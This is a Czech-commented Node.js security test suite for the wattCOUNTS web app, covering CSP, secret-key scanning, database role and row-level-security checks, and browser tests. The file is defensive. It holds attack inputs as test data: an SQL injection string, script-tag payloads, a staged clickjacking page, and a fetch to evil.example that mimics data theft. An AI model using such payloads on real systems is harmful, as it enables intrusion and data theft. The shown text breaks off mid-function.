// Bezpečnostní testy webu: postupy zabezpečení ze znalostí wattCOUNTS (sekce Zabezpečení).
// Spuštění: node tests/bezpecnost.js (součást npm test). V GitHub Actions s --osv (.github/workflows/bezpecnost.yml).
// 1) Stránky: pravidla prohlížeče (CSP), žádný kód přímo v HTML, žádné skripty z cizích serverů.
// 2) Klíče: v souborech není tajný klíč, v aplikaci je jen veřejný klíč Supabase, ID zařízení je náhodné.
// 3) Knihovny: verze v tests/knihovny.json sedí se soubory; s --osv dotaz do veřejné databáze zranitelností OSV.
// 4) Databáze: supabase/schema.sql v místním PostgreSQL 16 s rolemi jako v Supabase odolá útokům
//    a supabase/kontrola.sql (kontrola živé databáze, spouští ji správce) chybu pozná. Bez PostgreSQL se přeskočí (v CI selže).
// 5) Prohlížeč (Playwright): stránky vložené do cizí stránky se nezobrazí, CSP zastaví podvržený skript,
//    ID zařízení nikdy není v adrese. Bez Playwrightu se přeskočí.
// Na internet se připojuje jen s --osv. Živou databázi ani živý web netestuje.
"use strict";
const fs = require("fs");
const os = require("os");
const path = require("path");
const http = require("http");
const vm = require("vm");
const { execFileSync } = require("child_process");

const ROOT = path.join(__dirname, "..");
const read = f => fs.readFileSync(path.join(ROOT, f), "utf8");
// soubory v Gitu i nové, ještě neuložené (bez ignorovaných), aby test chytil klíč i v novém souboru před commitem
const tracked = execFileSync("git", ["ls-files", "--cached", "--others", "--exclude-standard"], { cwd: ROOT, encoding: "utf8" }).split("\n").filter(f => f && fs.existsSync(path.join(ROOT, f)));
let passed = 0, failed = 0, skipped = 0;
function ok(label, cond, detail) {
  if (cond) { passed++; console.log("✓ " + label); }
  else { failed++; console.log("✗ " + label + (detail ? " → " + detail : "")); }
  return !!cond;
}
const skip = (label, why) => { skipped++; console.log("– " + label + " (přeskočeno: " + why + ")"); };

// ---------- 1) Stránky ----------
// Stránky bez CSP: jen tyto, a jen protože nemají žádný vstup od uživatele.
const BEZ_CSP = {
  "docs/zakaznici-wattif.html": "dokument bez skriptů",
  "video-kit/engine/index.html": "skládání videí v Playwrightu, čte jen vlastní soubory"
};
const pages = tracked.filter(f => f.endsWith(".html") && !f.startsWith("tests/"));
const cspOf = html => { const m = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/); return m ? m[1] : null; };
const directives = csp => Object.fromEntries(csp.split(";").map(s => s.trim().split(/\s+/)).filter(a => a[0]).map(a => [a[0], a.slice(1)]));

function testPages() {
  for (const f of pages) {
    const html = read(f), csp = cspOf(html);
    ok(f + ": žádný kód přímo v HTML (<script> bez src, onclick= …, javascript:)",
      !/<script(?![^>]*\ssrc=)[^>]*>/i.test(html) && !/<[^>]+\son[a-z]+\s*=/i.test(html) && !/javascript:/i.test(html));
    const ext = [...html.matchAll(/<script[^>]*\ssrc="([^"]+)"/g)].map(m => m[1]).filter(s => /^(https?:)?\/\//i.test(s));
    ok(f + ": skripty jen z vlastních souborů, žádný z cizího serveru", ext.length === 0, ext.join(", "));
    if (BEZ_CSP[f]) { ok(f + ": bez CSP jen s důvodem (" + BEZ_CSP[f] + ")", f !== "docs/zakaznici-wattif.html" || !/<script/i.test(html)); continue; }
    if (!ok(f + ": má pravidla prohlížeče (CSP) před prvním skriptem", csp && html.indexOf("Content-Security-Policy") < (html.search(/<script/i) + 1 || Infinity))) continue;
    const d = directives(csp), bad = [];
    // Jediný povolený cizí skript: Cloudflare Turnstile, a jen na stránce přihlášení (bez uložených měření by ho nešlo načíst)
    const povolene = ["'self'", "'wasm-unsafe-eval'", ...(f === "nova/ucet/index.html" ? ["https://challenges.cloudflare.com"] : [])];
    if (!d["script-src"] || d["script-src"].some(t => !povolene.includes(t))) bad.push("script-src " + (d["script-src"] || []).join(" "));
    if ((d["default-src"] || []).join(" ") !== "'self'") bad.push("default-src");
    if ((d["object-src"] || []).join(" ") !== "'none'") bad.push("object-src");
    if (!["'self'", "'none'"].includes((d["base-uri"] || []).join(" "))) bad.push("base-uri");
    if (!d["form-action"]) bad.push("form-action chybí");
    for (const k of ["connect-src", "img-src", "media-src", "form-action"]) for (const t of d[k] || []) if (!/^'(self|none)'$|^(data|blob):$|^https:\/\/[a-z0-9.*-]+\.[a-z]{2,}(\/\S*)?$/.test(t)) bad.push(k + " " + t);
    ok(f + ": CSP pustí skripty jen ze souborů webu, bez eval a bez http://", bad.length === 0, bad.join("; "));
  }
  // Vlastní skripty bez eval a new Function (knihovny v vendor/ se nekontrolují)
  const own = tracked.filter(f => /\.(m?js)$/.test(f) && !/(^|\/)vendor\//.test(f) && !f.startsWith("tests/") && !f.startsWith("video-kit/"));
  const evil = own.filter(f => /\beval\s*\(|new Function\s*\(|set(Timeout|Interval)\s*\(\s*["'`]/.test(read(f)));
  ok("vlastní skripty aplikace nepoužívají eval ani new Function (" + own.length + " souborů)", evil.length === 0, evil.join(", "));
}

// ---------- 2) Klíče ----------
function testKeys() {
  const SECRET = [
    [/sb_secret_[A-Za-z0-9_-]{10,}/, "tajný klíč Supabase"], [/-----BEGIN [A-Z ]*PRIVATE KEY-----/, "soukromý klíč"],
    [/\bgh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}/, "token GitHubu"], [/\bsk-(ant-|proj-)?[A-Za-z0-9_-]{30,}/, "klíč k AI"],
    [/\bAKIA[0-9A-Z]{16}\b/, "klíč AWS"], [/\bAIza[0-9A-Za-z_-]{35}\b/, "klíč Googlu"], [/\bhf_[A-Za-z0-9]{30,}/, "token Hugging Face"],
    [/\b(sk|rk)_live_[A-Za-z0-9]{20,}|whsec_[A-Za-z0-9]{20,}/, "klíč Stripe"], [/postgres(ql)?:\/\/[^\s:@/]+:[^\s@/]+@/, "heslo databáze v adrese"]
  ];
  const text = tracked.filter(f => !/\.(png|jpe?g|webp|gif|ico|wasm|task|tflite|bin|mp4|webm|mp3|wav|ttf|woff2?|pdf|glb|zip)$/i.test(f) && !/(^|\/)vendor\//.test(f));
  const found = [];
  for (const f of text) {
    let s; try { s = read(f); } catch (e) { continue; }
    for (const [re, what] of SECRET) if (re.test(s)) found.push(f + " (" + what + ")");
    // JWT klíč Supabase: smí být jen s rolí anon (starý veřejný klíč), nikdy service_role
    for (const m of s.matchAll(/eyJ[A-Za-z0-9_-]{10,}\.(eyJ[A-Za-z0-9_-]{10,})\.[A-Za-z0-9_-]{10,}/g)) {
      try { const role = JSON.parse(Buffer.from(m[1], "base64url").toString()).role; if (role && role !== "anon") found.push(f + " (klíč s rolí " + role + ")"); } catch (e) { }
    }
  }
  ok("v " + text.length + " souborech repozitáře není tajný klíč, token ani heslo", found.length === 0, found.join(", "));
  const keys = [...new Set(text.flatMap(f => { try { return read(f).match(/sb_[a-z]+_[A-Za-z0-9_-]{10,}/g) || []; } catch (e) { return []; } }))];
  ok("v aplikaci je jen veřejný (publishable) klíč Supabase", keys.length > 0 && keys.every(k => k.startsWith("sb_publishable_")), keys.map(k => k.slice(0, 16) + "…").join(", "));
  const share = read("share.js");
  ok("anonymní ID zařízení vzniká z kryptograficky náhodných čísel (crypto.randomUUID), ne z Math.random",
    /crypto\.randomUUID/.test(share) && !/Math\.random/.test(share));
  const ign = read(".gitignore");
  ok(".gitignore drží mimo repozitář soubory s tajnými údaji (.env, *.pem, *.key, podpisové klíče Androidu)", [".env", ".env.*", "*.pem", "*.key", "*.keystore", "*.jks"].every(x => ign.split("\n").includes(x)));
  // wattcounts.app (Cloudflare Worker wattcounts, 17. 12. 2026): zveřejní se jen aplikace, s bezpečnostními hlavičkami
  const wr = JSON.parse(read("wrangler.json")), skryt = read(".assetsignore").split("\n"), hl = read("_headers");
  const interni = [".git", ".github/", ".claude/", "docs/", "supabase/", "tests/", "video-kit/", "nativni/", "*.md", "package.json", "wrangler.json", "node_modules/"];
  ok("wattcounts.app: Worker wattcounts zveřejní jen aplikaci, ne interní podklady, testy ani sadu na videa", wr.name === "wattcounts" && wr.assets && wr.assets.directory === "." && !wr.main && interni.every(x => skryt.includes(x)), interni.filter(x => !skryt.includes(x)).join(", "));
  ok("wattcounts.app: hlavičky proti vložení do cizí stránky, jen HTTPS a Cloudflare do stránek nic nevkládá (no-transform)",
    /^\/\*$/m.test(hl) && ["X-Frame-Options: DENY", "Content-Security-Policy: frame-ancestors 'none'", "Strict-Transport-Security: max-age=31536000", "X-Content-Type-Options: nosniff", "Permissions-Policy: camera=(self), microphone=(), geolocation=()", "Cache-Control: public, max-age=0, must-revalidate, no-transform"].every(h => hl.includes("  " + h)));
  // Android (Capacitor, od 21. 12. 2026): obal app.wattcounts ukáže wattcounts.app ve vlastním okně, bez Chromu.
  // assetlinks.json zůstává: dokládá, že doména a aplikace podepsaná tímto klíčem k sobě patří (odkazy a přihlášení v aplikaci).
  const al = JSON.parse(read(".well-known/assetlinks.json")), cap = JSON.parse(read("nativni/capacitor.config.json")), gr = read("nativni/android/app/build.gradle");
  ok("Android: obal app.wattcounts otevírá jen https://wattcounts.app a assetlinks.json patří stejné aplikaci (otisky klíčů ve správném tvaru, zveřejní se)",
    al.length > 0 && al.every(x => x.relation.includes("delegate_permission/common.handle_all_urls") && x.target.namespace === "android_app" && x.target.package_name === cap.appId &&
      x.target.sha256_cert_fingerprints.length > 0 && x.target.sha256_cert_fingerprints.every(f => /^([0-9A-F]{2}:){31}[0-9A-F]{2}$/.test(f))) &&
    cap.appId === "app.wattcounts" && new URL(cap.server.url).origin === "https://wattcounts.app" && !cap.server.cleartext && !cap.server.allowNavigation && !skryt.some(x => /well-known/.test(x)), JSON.stringify(cap.server));
  // 23. 12. 2026: záloha u Googlu by odnesla míry a komfort jezdce, i když Zásady slibují, že zůstanou v zařízení
  const mf = read("nativni/android/app/src/main/AndroidManifest.xml");
  ok("Android: data jezdce nejdou do zálohy Googlu, jen oprávnění internet a kamera, bez sítě stránka se Zkusit znovu",
    /android:allowBackup="false"/.test(mf) && [...mf.matchAll(/uses-permission android:name="([^"]+)"/g)].map(m => m[1].split(".").pop()).join() === "INTERNET,CAMERA" && !/usesCleartextTraffic="true"|debuggable/.test(mf) && !/debuggable\s+true/.test(gr) &&
    fs.existsSync(path.join(ROOT, "nativni/www", cap.server.errorPath)) && read("nativni/www/" + cap.server.errorPath).includes(`href="${cap.server.url}"`));
  const bs = {}; vm.runInNewContext(read("nativni/www/bez-site.js").replace("const TEXTY", "bs.T").split("const kod")[0], { bs });
  const rozdil = fs.readdirSync(path.join(ROOT, "nova/texty")).map(f => f.slice(0, -3)).filter(k => { const T = {}; vm.runInNewContext(read(`nova/texty/${k}.js`), { window: T }); const S = Object.values(T)[0]; return !bs.T[k] || bs.T[k][0] !== S.spojeni || bs.T[k][1] !== S["e.znovu"]; });
  ok("Android bez sítě: věty ve všech jazycích aplikace a stejné jako v ní", rozdil.length === 0, rozdil.join(", "));
  ok("Android: heslo podpisového klíče obalu jen z prostředí sestavení, v repozitáři není", /storePassword System\.getenv\("WATT_KS_HESLO"\)/.test(gr) && !/(store|key)Password\s+["']/.test(gr));
}

// ---------- 3) Knihovny ----------
async function testLibs(osv) {
  const L = JSON.parse(read("tests/knihovny.json")).knihovny;
  const bad = L.filter(k => !fs.existsSync(path.join(ROOT, k.soubor)) || (k.obsahuje ? !read(k.soubor).includes(k.obsahuje) : !k.soubor.includes(k.verze)));
  ok("tests/knihovny.json: verze " + L.length + " převzatých knihoven sedí se soubory", bad.length === 0, bad.map(k => k.nazev).join(", "));
  const vendored = tracked.filter(f => /(^|\/)vendor\/[^/]+\.(m?js)$|(^|\/)vendor\/[^/]+\/[^/]+\.js$/.test(f));
  const unlisted = vendored.filter(f => !L.some(k => path.dirname(k.soubor) === path.dirname(f)));
  ok("každá složka s převzatými skripty má záznam v tests/knihovny.json", unlisted.length === 0, unlisted.join(", "));
  if (!osv) { skip("známé zranitelnosti knihoven (OSV)", "jen s --osv, běží v GitHub Actions"); return; }
  const r = await fetch("https://api.osv.dev/v1/querybatch", { method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ queries: L.map(k => ({ package: { ecosystem: "npm", name: k.nazev }, version: k.verze })) }) });
  const j = await r.json();
  const vuln = (j.results || []).flatMap((x, i) => (x.vulns || []).map(v => L[i].nazev + " " + L[i].verze + ": " + v.id));
  ok("databáze zranitelností OSV nezná žádnou díru v převzatých knihovnách", r.ok && j.results && j.results.length === L.length && vuln.length === 0, r.ok ? vuln.join(", ") : "OSV odpověděla " + r.status);
}

// ---------- 4) Databáze ----------
function pgBin() {
  for (const d of ["/usr/lib/postgresql/16/bin", "/usr/lib/postgresql/17/bin"]) if (fs.existsSync(path.join(d, "initdb"))) return d;
  try { const d = execFileSync("pg_config", ["--bindir"], { encoding: "utf8" }).trim(); if (fs.existsSync(path.join(d, "initdb"))) return d; } catch (e) { }
  return null;
}
function testDatabase() {
  const bin = pgBin();
  if (!bin) {
    if (process.env.CI) { ok("PostgreSQL pro test databáze je k dispozici", false, "v CI musí běžet"); return; }
    skip("pravidla databáze (supabase/schema.sql)", "chybí PostgreSQL 16"); return;
  }
  // PostgreSQL nesmí běžet pod rootem: v cloudovém kontejneru se spustí jako uživatel postgres
  const asPg = process.getuid && process.getuid() === 0;
  const dir = fs.mkdtempSync(path.join(asPg ? "/tmp" : os.tmpdir(), "wattif-db-"));
  const port = String(55000 + Math.floor(Math.random() * 5000));
  const run = (cmd, args, opts) => execFileSync(asPg ? "runuser" : cmd, asPg ? ["-u", "postgres", "--", cmd, ...args] : args, Object.assign({ encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] }, opts));
  if (asPg) { fs.chmodSync(dir, 0o755); execFileSync("chown", ["postgres", dir]); }
  const data = path.join(dir, "data");
  try {
    run(path.join(bin, "initdb"), ["-D", data, "-U", "postgres", "-A", "trust", "--no-sync"]);
    run(path.join(bin, "pg_ctl"), ["-D", data, "-o", `-p ${port} -k ${dir} -c fsync=off`, "-l", path.join(dir, "log.txt"), "-w", "start"]);
    dbAttacks(dir, port);
  } catch (e) {
    ok("místní PostgreSQL se spustí", false, String(e.stderr || e.message).split("\n")[0]);
  } finally {
    try { run(path.join(bin, "pg_ctl"), ["-D", data, "-m", "immediate", "stop"]); } catch (e) { }
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
function dbAttacks(sock, port) {
  const psql = (sql, role, db = "utok") => {
    try { return { ok: true, out: execFileSync("psql", ["-X", "-q", "-At", "-v", "ON_ERROR_STOP=1", "-h", sock, "-p", port, "-U", "postgres", "-d", db], { input: (role ? `set role ${role};\n` : "") + sql, encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] }).trim() }; }
    catch (e) { const t = String(e.stderr || e.message).trim().split("\n"); return { ok: false, out: t.find(l => /ERROR/.test(l)) || t.pop() }; }
  };
  psql("create database utok", null, "postgres");
  // Prostředí jako v Supabase: role a výchozí práva, která Supabase dává každé nové tabulce a funkci
  psql(`create role anon nologin noinherit; create role authenticated nologin noinherit; create role service_role nologin noinherit bypassrls;
    grant usage on schema public to anon, authenticated, service_role;
    alter default privileges in schema public grant all on tables to anon, authenticated, service_role;
    alter default privileges in schema public grant all on functions to anon, authenticated, service_role;
    alter default privileges in schema public grant all on sequences to anon, authenticated, service_role;`);
  const sch = read("supabase/schema.sql");
  let r = psql(sch); ok("databáze: schema.sql projde a ohlásí „Ochrana je zapnutá“", r.ok && /Ochrana je zapnutá/.test(r.out), r.out);
  r = psql(sch); ok("databáze: schema.sql jde spustit znovu", r.ok && /Ochrana je zapnutá/.test(r.out), r.out);

  const C = `"consent":{"v":"2026-11-08","at":"2026-12-14T10:00:00.000Z"}`;
  const dev = () => crypto.randomUUID();
  const ins = (data, o = {}) => `insert into public.submissions (device_id, kind, schema_ver, data) values ('${o.dev || dev()}', '${o.kind || "position"}', ${o.ver ?? 1}, '${data}'::jsonb)`;
  const good = `{"knee":145.2,"hip":42,"mode":"fixed","name":"P1",${C}}`;
  const D1 = dev();
  r = psql(ins(good, { dev: D1 }), "anon"); ok("databáze: platný zápis z aplikace (role anon) projde", r.ok, r.out);
  r = psql(`insert into public.submissions (device_id, kind, schema_ver, data) select '${D1}', 'cda', 1, '${good}'::jsonb from generate_series(1,2)`, "anon"); ok("databáze: zápis víc řádků najednou projde", r.ok, r.out);

  const denied = [
    ["číst tabulku", "select * from public.submissions limit 1"], ["spočítat řádky", "select count(*) from public.submissions"],
    ["změnit data", "update public.submissions set kind='cda'"], ["smazat data", "delete from public.submissions"],
    ["vyprázdnit tabulku", "truncate public.submissions"], ["vypnout RLS", "alter table public.submissions disable row level security"],
    ["smazat tabulku", "drop table public.submissions"], ["vrátit zapsaný řádek (return=representation)", ins(good) + " returning *"],
    ["přepsat řádek přes upsert", ins(good) + " on conflict (id) do update set kind='cda'"],
    ["zadat vlastní id", `insert into public.submissions (id, device_id, kind, data) overriding system value values (999, '${dev()}', 'cda', '${good}'::jsonb)`],
    ["podvrhnout čas zápisu (obejít denní limit)", `insert into public.submissions (device_id, kind, created_at, data) values ('${dev()}', 'cda', now() - interval '2 days', '${good}'::jsonb)`],
    ["volat pomocnou kontrolu dat", "select public.submission_json_ok('{}'::jsonb, 0)"], ["volat funkci limitu", "select public.limit_submissions()"],
    ["vytvořit vlastní funkci", "create function public.x() returns int language sql as $$ select 1 $$"]
  ];
  for (const [label, sql] of denied) { r = psql(sql, "anon"); ok("databáze: anon nesmí " + label, !r.ok, r.out); }
  for (const [label, sql] of [["číst", "select * from public.submissions limit 1"], ["zapisovat", ins(good)], ["mazat", "delete from public.submissions"], ["volat get_my_data", `select * from public.get_my_data('${D1}')`]]) {
    r = psql(sql, "authenticated"); ok("databáze: přihlášený uživatel (authenticated) nesmí " + label, !r.ok, r.out);
  }
  const rejected = [
    ["HTML a skript", `{"name":"<script>alert(1)</script>",${C}}`], ["e-mail", `{"name":"jan@example.com",${C}}`],
    ["odkaz", `{"name":"https://evil.example",${C}}`], ["volný text", `{"note":"bolí mě koleno",${C}}`],
    ["text delší než 40 znaků", `{"name":"${"a".repeat(41)}",${C}}`], ["klíč s nepovolenými znaky", `{"bad key":1,${C}}`],
    ["obrovské číslo", `{"x":1e12,${C}}`], ["číslo s 16 tisíci nulami (řádek o 410 B by se stahoval jako 15 MB)", `{"x":1e-16000,${C}}`], ["vnoření hlubší než 6", `{"a":{"b":{"c":{"d":{"e":{"f":{"g":{"h":1}}}}}}},${C}}`],
    ["pole delší než 500", `{"a":[${Array(501).fill(1).join(",")}],${C}}`],
    ["víc než 64 klíčů", `{${Array.from({ length: 65 }, (_, i) => `"k${i}":1`).join(",")},${C}}`],
    ["záznam bez souhlasu", `{"knee":145}`], ["souhlas ve špatném tvaru", `{"knee":145,"consent":{"v":"ano","at":"vcera"}}`],
    ["data jako pole místo objektu", "[1,2,3]"], ["neznámý druh záznamu", good, { kind: "admin" }], ["verze schématu 0", good, { ver: 0 }]
  ];
  for (const [label, data, o] of rejected) { r = psql(ins(data, o), "anon"); ok("databáze odmítne: " + label, !r.ok, r.out); }
  r = psql(`insert into public.submissions (device_id, kind, data) values ('${dev()}', 'cda', jsonb_build_object('a', (select jsonb_agg(g) from generate_series(1, 500) g), 'b', (select jsonb_agg(g) from generate_series(1, 500) g), 'c', (select jsonb_agg(g*1.123456789) from generate_series(1, 500) g), 'consent', '{"v":"2026-11-08","at":"2026-12-14T10:00:00Z"}'::jsonb))`, "anon");
  ok("databáze odmítne: záznam nad 16 kB", !r.ok, r.out);

  r = psql(`select count(*) from public.get_my_data('${D1}')`, "anon"); ok("databáze: get_my_data vrátí vlastní data", r.ok && r.out === "3", r.out);
  r = psql(`select count(*) from public.get_my_data('${dev()}')`, "anon"); ok("databáze: get_my_data s cizím náhodným ID nevrátí nic", r.ok && r.out === "0", r.out);
  r = psql(`select count(*) from public.get_my_data('x'' or 1=1 --')`, "anon"); ok("databáze: SQL injection místo ID neprojde (ID musí být UUID)", !r.ok, r.out);
  const before = psql("select count(*) from public.submissions").out;
  r = psql(`select public.delete_my_data('${dev()}')`, "anon"); ok("databáze: delete_my_data s cizím ID nic nesmaže", r.ok && r.out === "0", r.out);
  r = psql("select public.delete_my_data(gen_random_uuid()) from generate_series(1, 200); select count(*) from public.get_my_data(gen_random_uuid());".repeat(3), "anon"); ok("databáze: 600 cizích volání s vymyšleným ID nezablokuje práva ostatních", r.ok && psql(`select count(*) from public.get_my_data('${D1}')`, "anon").out === "3", r.out.slice(-200));
  r = psql("select public.delete_my_data(null)", "anon"); ok("databáze: delete_my_data bez ID nic nesmaže", r.ok && (r.out === "0" || r.out === ""), r.out);
  ok("databáze: po pokusech o smazání zůstala všechna data", psql("select count(*) from public.submissions").out === before);

  const D2 = dev();
  r = psql(`insert into public.submissions (device_id, kind, data) select '${D2}', 'cda', '${good}'::jsonb from generate_series(1,50)`, "anon"); ok("limit: 50 zápisů z jednoho zařízení za den projde", r.ok, r.out);
  r = psql(ins(good, { dev: D2 }), "anon"); ok("limit: 51. zápis z jednoho zařízení za den databáze odmítne", !r.ok && /Příliš mnoho/.test(r.out), r.out);
  const D3 = dev();
  r = psql(`insert into public.submissions (device_id, kind, data) select '${D3}', 'cda', '${good}'::jsonb from generate_series(1,80)`, "anon");
  ok("limit: 80 řádků z jednoho zařízení v jednom požadavku databáze odmítne a nic neuloží", !r.ok && /Příliš mnoho/.test(r.out) && psql(`select count(*) from public.submissions where device_id='${D3}'`).out === "0", r.out);
  const n = Number(psql("select count(*) from public.submissions where created_at > now() - interval '1 hour'").out);
  r = psql(`insert into public.submissions (device_id, kind, data) select gen_random_uuid(), 'cda', '${good}'::jsonb from generate_series(1, ${600 - n})`, "anon"); ok("limit: do 600 zápisů za hodinu celkem projde", r.ok, r.out);
  r = psql(ins(good), "anon"); ok("limit: 601. zápis za hodinu (i z nového zařízení) databáze odmítne", !r.ok && /přetížená/.test(r.out), r.out);
  psql(`alter table public.submissions disable trigger limit_submissions; update public.submissions set created_at = now() - interval '2 hours';
    insert into public.submissions (device_id, kind, data, created_at) select gen_random_uuid(), 'cda', '${good}'::jsonb, now() - interval '2 hours' from generate_series(1, 5000 - (select count(*) from public.submissions)::int);
    alter table public.submissions enable trigger limit_submissions;`);
  r = psql(ins(good), "anon"); ok("limit: 5001. zápis za den databáze odmítne", !r.ok && /přetížená/.test(r.out), r.out);

  // Kontrola živé databáze (supabase/kontrola.sql): na správně nastavené databázi vše ok, chybu pozná
  const k = read("supabase/kontrola.sql");
  const rows = s => s.split("\n").filter(Boolean).map(l => l.split("|"));
  r = psql(k); const all = r.ok ? rows(r.out) : [];
  ok("kontrola.sql: na databázi podle schema.sql je všech " + all.length + " bodů v pořádku", r.ok && all.length === 16 && all.every(x => x[2] === "t"), r.ok ? all.filter(x => x[2] !== "t").map(x => x[0] + " " + x[3]).join("; ") : r.out);
  r = psql(`begin; alter table public.submissions disable row level security; grant select on public.submissions to anon; create table public.tajne(x int); grant select on public.tajne to anon;
    grant execute on function public.submission_json_ok(jsonb,int) to anon; alter table public.submissions disable trigger limit_submissions; insert into public.limity values ('volani_hodina', 60, 'stará pravidla');\n${k}\nrollback;`);
  const badRows = r.ok ? rows(r.out).filter(x => x[2] === "f").map(x => x[0]) : [];
  ok("kontrola.sql: pozná vypnuté RLS, čtení pro anon, tabulku bez RLS, funkci pro anon, vypnutý limit i stará pravidla", ["11", "1", "2", "6", "7", "8", "10"].every(x => badRows.includes(x)), r.ok ? "selhaly body " + badRows.join(", ") : r.out);
  ok("kontrola.sql jen čte (žádný příkaz, který by něco změnil)", !/\b(insert|update|delete|alter|drop|grant|revoke|create|truncate)\b/i.test(k.replace(/^--.*$/gm, "").replace(/'[^']*'/g, "")));
}

// ---------- 5) Prohlížeč ----------
const TYPES = { ".html": "text/html; charset=utf-8", ".js": "text/javascript; charset=utf-8", ".mjs": "text/javascript; charset=utf-8", ".css": "text/css; charset=utf-8",
  ".json": "application/json", ".webmanifest": "application/manifest+json", ".png": "image/png", ".svg": "image/svg+xml", ".wasm": "application/wasm" };
function startServer() {
  const server = http.createServer((req, res) => {
    let p = decodeURIComponent(req.url.split("?")[0]); if (p.endsWith("/")) p += "index.html";
    // Útočník: cizí web (jiný původ: localhost místo 127.0.0.1), který stránku vloží do rámečku a přes ni položí svá tlačítka
    if (p === "/__utocnik") {
      const u = new URL(req.url, "http://x").searchParams.get("u") || "";
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><h1>Vyhraj kolo!</h1><iframe src="http://127.0.0.1:${server.address().port}/${encodeURI(u)}" width="800" height="600"></iframe>`); return;
    }
    const f = path.join(ROOT, p);
    if (!f.startsWith(ROOT + path.sep) || !fs.existsSync(f) || !fs.statSync(f).isFile()) { res.writeHead(404); res.end("nenalezeno"); return; }
    res.writeHead(200, { "Content-Type": TYPES[path.extname(f)] || "application/octet-stream", "Cache-Control": "no-store" });
    fs.createReadStream(f).pipe(res);
  });
  return new Promise(resolve => server.listen(0, "127.0.0.1", () => resolve(server)));
}
// Stránky, které jdou vložit do cizí stránky a mají tlačítka: všechny se ve vloženém rámečku musí skrýt
const FRAMED = ["index.html", "nova/", "nova/ucet/", "podminky.html", "soukromi.html", "terms.html", "privacy.html", "licence.html", "early-access.html", "video-kit/tts/"];
async function testBrowser() {
  let pw; try { pw = require("playwright"); } catch (e) { skip("zkoušky v prohlížeči", "chybí Playwright"); return; }
  const server = await startServer(), base = "http://127.0.0.1:" + server.address().port + "/";
  const browser = await pw.chromium.launch();
  try {
    const ctx = await browser.newContext({ serviceWorkers: "block" });
    for (const p of FRAMED) {
      const page = await ctx.newPage();
      const attacker = "http://localhost:" + server.address().port + "/__utocnik?u=" + encodeURIComponent(p);
      await page.goto(attacker, { waitUntil: "load" }).catch(() => { });
      await page.waitForTimeout(300);
      const top = page.url(), frame = page.frames().find(f => f.url().startsWith(base)); // stránka přihlášení a aplikace na sebe přesměrují
      // stav: "skryto" (obsah se nevykreslí), "odešel" (stránka přesměrovala celé okno pryč od útočníka), jinak "vidět"
      const state = !top.startsWith("http://localhost:") ? "odešel" : !frame ? "nenačteno"
        : await frame.evaluate(() => getComputedStyle(document.body).display === "none" ? "skryto" : "vidět").catch(e => "chyba " + e.message.split("\n")[0]);
      ok("rámeček: " + p + " vložená do cizí stránky se nezobrazí", state === "skryto" || state === "odešel", state);
      await page.close();
    }
    // CSP v aplikaci: podvržený skript přímo v HTML ani skript z cizího serveru se nespustí
    const page = await ctx.newPage();
    await page.route("https://evil.example/**", r => r.fulfill({ contentType: "text/javascript", body: "window.__evil = 1" }));
    await page.goto(base + "index.html");
    const ran = await page.evaluate(() => new Promise(res => {
      const a = document.createElement("script"); a.textContent = "window.__inline = 1"; document.head.appendChild(a);
      const b = document.createElement("script"); b.src = "https://evil.example/x.js"; b.onerror = b.onload = () => res({ inline: !!window.__inline, ext: !!window.__evil }); document.head.appendChild(b);
      setTimeout(() => res({ inline: !!window.__inline, ext: !!window.__evil }), 2000);
    }));
    ok("CSP: podvržený skript v HTML ani skript z cizího serveru se v aplikaci nespustí", !ran.inline && !ran.ext, JSON.stringify(ran));
    const leak = await page.evaluate(async () => { try { await fetch("https://evil.example/ukradeno?d=1"); return true; } catch (e) { return false; } });
    ok("CSP: aplikace nepošle data na cizí server", !leak);
    await page.close();
    // ID zařízení: stažení vlastních dat ho pošle v těle požadavku, nikdy v adrese
    const id = crypto.randomUUID(), seen = [];
    const p2 = await ctx.newPage();
    await p2.addInitScript(i => { localStorage.setItem("wattif.jazyk", "cs"); localStorage.setItem("aero.device", i); localStorage.setItem("aero.share.consent", JSON.stringify({ v: "2026-11-08", at: new Date().toISOString() })); }, id);
    await p2.route("https://*.supabase.co/**", r => { seen.push({ url: r.request().url(), method: r.request().method(), body: r.request().postData() || "" }); r.fulfill({ contentType: "application/json", body: "[]" }); });
    await p2.goto(base + "soukromi.html");
    await p2.locator("#md-get").click();
    await p2.waitForFunction(() => /Ve výzkumné databázi nejsou/.test(document.getElementById("md-msg").textContent), null, { timeout: 5000 }).catch(() => { });
    ok("ID zařízení: stažení vlastních dat ho pošle jen v těle požadavku (POST), nikdy v adrese", seen.length === 1 && seen[0].method === "POST" && !seen[0].url.includes(id) && seen[0].body.includes(id), JSON.stringify(seen.map(s => s.method + " " + s.url)));
    ok("ID zařízení: není v adrese stránky", !p2.url().includes(id));
    // Uložení souboru (25. 12. 2026): v prohlížeči stažení, v obalu pro Android doplněk Soubor, po zrušení výběru žádné „uloženo“
    await p2.unroute("https://*.supabase.co/**"); await p2.route("https://*.supabase.co/**", r => r.fulfill({ contentType: "application/json", body: '[{"kind":"cda","data":{"cda":0.25}}]' }));
    const zprava = () => p2.locator("#md-msg").innerText();
    const [stazeni] = await Promise.all([p2.waitForEvent("download"), p2.locator("#md-get").click()]);
    const obsah = JSON.parse(fs.readFileSync(await stazeni.path(), "utf8"));
    ok("uložení souboru: v prohlížeči se vlastní data stáhnou jako .json", /\.json$/.test(stazeni.suggestedFilename()) && obsah.device_id === id && obsah.records.length === 1, stazeni.suggestedFilename());
    await p2.evaluate(() => { document.getElementById("md-msg").textContent = ""; window.__volani = []; window.Capacitor = { Plugins: { Soubor: { uloz: async o => { window.__volani.push(o); return { ulozeno: window.__volani.length > 1 }; } } } }; });
    await p2.locator("#md-get").click(); await p2.waitForFunction(() => window.__volani.length === 1); await p2.waitForTimeout(100); const zruseno = await zprava();
    await p2.locator("#md-get").click(); await p2.waitForFunction(() => window.__volani.length === 2 && document.getElementById("md-msg").textContent && !/…$/.test(document.getElementById("md-msg").textContent)).catch(() => { });
    const volani = await p2.evaluate(() => window.__volani);
    ok("uložení souboru: v aplikaci pro Android dostane doplněk název a obsah, zrušený výběr nehlásí uložení", zruseno === "" && await zprava() !== "" && /\.json$/.test(volani[0].nazev) && JSON.parse(volani[0].text).records.length === 1, JSON.stringify([zruseno, await zprava()]));
